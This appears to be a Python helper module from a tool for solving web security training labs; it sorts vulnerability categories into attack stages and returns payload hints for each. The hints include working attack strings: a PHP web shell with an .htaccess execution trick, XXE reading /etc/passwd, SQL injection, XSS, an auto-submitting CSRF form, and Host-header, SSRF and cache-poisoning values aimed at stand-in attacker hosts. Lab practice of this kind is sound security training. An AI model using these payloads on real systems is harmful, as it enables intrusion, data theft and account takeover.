from __future__ import annotations

from .payloads import (
    build_comment_xss_strategies,
    build_feedback_oast_strategies,
    build_path_traversal_candidates,
    build_ssrf_stock_targets,
)

CATEGORY_STAGE = {
    "recon": "S1 Foothold",
    "auth": "S1 Foothold",
    "brute-force": "S1 Foothold",
    "xss": "S1 Foothold",
    "web-cache-poisoning": "S1 Foothold",
    "host-header": "S1 Foothold",
    "request-smuggling": "S1 Foothold",
    "websocket": "S1 Foothold",
    "lab": "S1 Foothold",
    "information-disclosure": "S1 Foothold",
    "oauth": "S2 PrivEsc",
    "access-control": "S2 PrivEsc",
    "cors": "S2 PrivEsc",
    "csrf": "S2 PrivEsc",
    "password-reset": "S2 PrivEsc",
    "sqli": "S2 PrivEsc",
    "jwt": "S2 PrivEsc",
    "graphql": "S2 PrivEsc",
    "api": "S2 PrivEsc",
    "prototype-pollution": "S2 PrivEsc",
    "xxe": "S3 Exfil",
    "ssrf": "S3 Exfil",
    "ssti": "S3 Exfil",
    "sspp": "S3 Exfil",
    "lfi": "S3 Exfil",
    "upload": "S3 Exfil",
    "deserialization": "S3 Exfil",
    "cmdi": "S3 Exfil",
    "exploit-server": "Utility",
}


def stage_for_category(category: str) -> str:
    return CATEGORY_STAGE.get(category, "Other")


def payload_hints_for_category(category: str) -> list[str]:
    if category == "xss":
        hints = [
            strategy["comment"] if "comment" in strategy else strategy.get("website", "")
            for strategy in build_comment_xss_strategies()
        ]
        hints.extend(
            [
                '"><svg/onload=alert(1)>',
                "javascript:alert(1)",
                "javascript:print()//http:",
            ]
        )
        return [hint for hint in hints if hint]

    if category == "lfi":
        return build_path_traversal_candidates("image.jpg")[:6]

    if category == "ssrf":
        return [payload for _label, payload in build_ssrf_stock_targets("https://exploit-server.example", "/product/nextProduct")[:6]]

    if category == "cmdi":
        return [strategy["value"] for strategy in build_feedback_oast_strategies("xxxx.burpcollaborator.net")[:5]]

    if category == "upload":
        return [
            '<?php if (isset($_GET["cmd"])) { system($_GET["cmd"]); } ?>',
            ".htaccess => AddType application/x-httpd-php .pwn",
            "shell.pwn?cmd=id",
        ]

    if category == "sqli":
        return ["'", "'-- -", "' UNION SELECT NULL-- -", "'||(SELECT pg_sleep(10))--"]

    if category == "graphql":
        return [
            '{"query":"query { __typename }"}',
            '{"query":"{__schema{types{name}}}"}',
            "/graphql",
            "/api/graphql",
        ]

    if category == "api":
        return ["/api", "/openapi.json", "/swagger.json", "Accept: application/json"]

    if category == "csrf":
        return [
            '<form action="https://target/my-account/change-email" method="POST">',
            '<input name="email" value="attacker@example.com">',
            '<script>document.forms[0].submit()</script>',
        ]

    if category == "host-header":
        return ["Host: attacker.example", "X-Forwarded-Host: attacker.example", "X-Host: attacker.example"]

    if category == "web-cache-poisoning":
        return ["X-Forwarded-Host: attacker.example", "Pragma: x-get-cache-key", "/resources/js/tracking.js"]

    if category == "request-smuggling":
        return ["CL.TE", "TE.CL", "Transfer-Encoding: chunked", "User-Agent: smuggy_request"]

    if category == "xxe":
        return [
            '<?xml version="1.0"?><!DOCTYPE stockCheck [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><stockCheck><productId>&xxe;</productId></stockCheck>',
            '<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>',
            "/resources/js/xmlStockCheckPayload.js",
        ]

    if category == "ssti":
        return ["{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}"]

    if category == "sspp":
        return ['{"__proto__":{"status":"pwned"}}', "__proto__[status]=pwned"]

    if category == "prototype-pollution":
        return ["?__proto__[x]=y", "?constructor[prototype][x]=y", "JSON body: {\"__proto__\":{\"x\":\"y\"}}"]

    if category == "deserialization":
        return ["PHP: O:4:\"User\":...", "Ruby: BAhv...", "Java: rO0AB..."]

    if category == "access-control":
        return ["/admin", "/admin/delete?username=carlos", "/resources/js/viewTranscript.js"]

    if category == "auth":
        return ["wiener:peter", "/login", "/forgot-password", "/accountDetails"]

    if category == "brute-force":
        return ["/login", "username=carlos", "password=peter", "no captcha / no rate-limit hints"]

    if category == "password-reset":
        return ["/forgot-password", "/forgotpassword", "reset poisoning via Host header", "predictable token review"]

    if category == "jwt":
        return ["alg:none", "jwk header", "jku header", "kid traversal", ".well-known/jwks.json"]

    if category == "cors":
        return ["Origin: https://attacker.example", "Access-Control-Allow-Credentials", "stock.<labid>.web-security-academy.net"]

    if category == "exploit-server":
        return [
            "/exploit",
            "<script>alert(1)</script>",
            '<iframe src="https://lab/" onload="this.contentWindow.postMessage(\'javascript:print()//http:\',\'*\')"></iframe>',
        ]

    return []
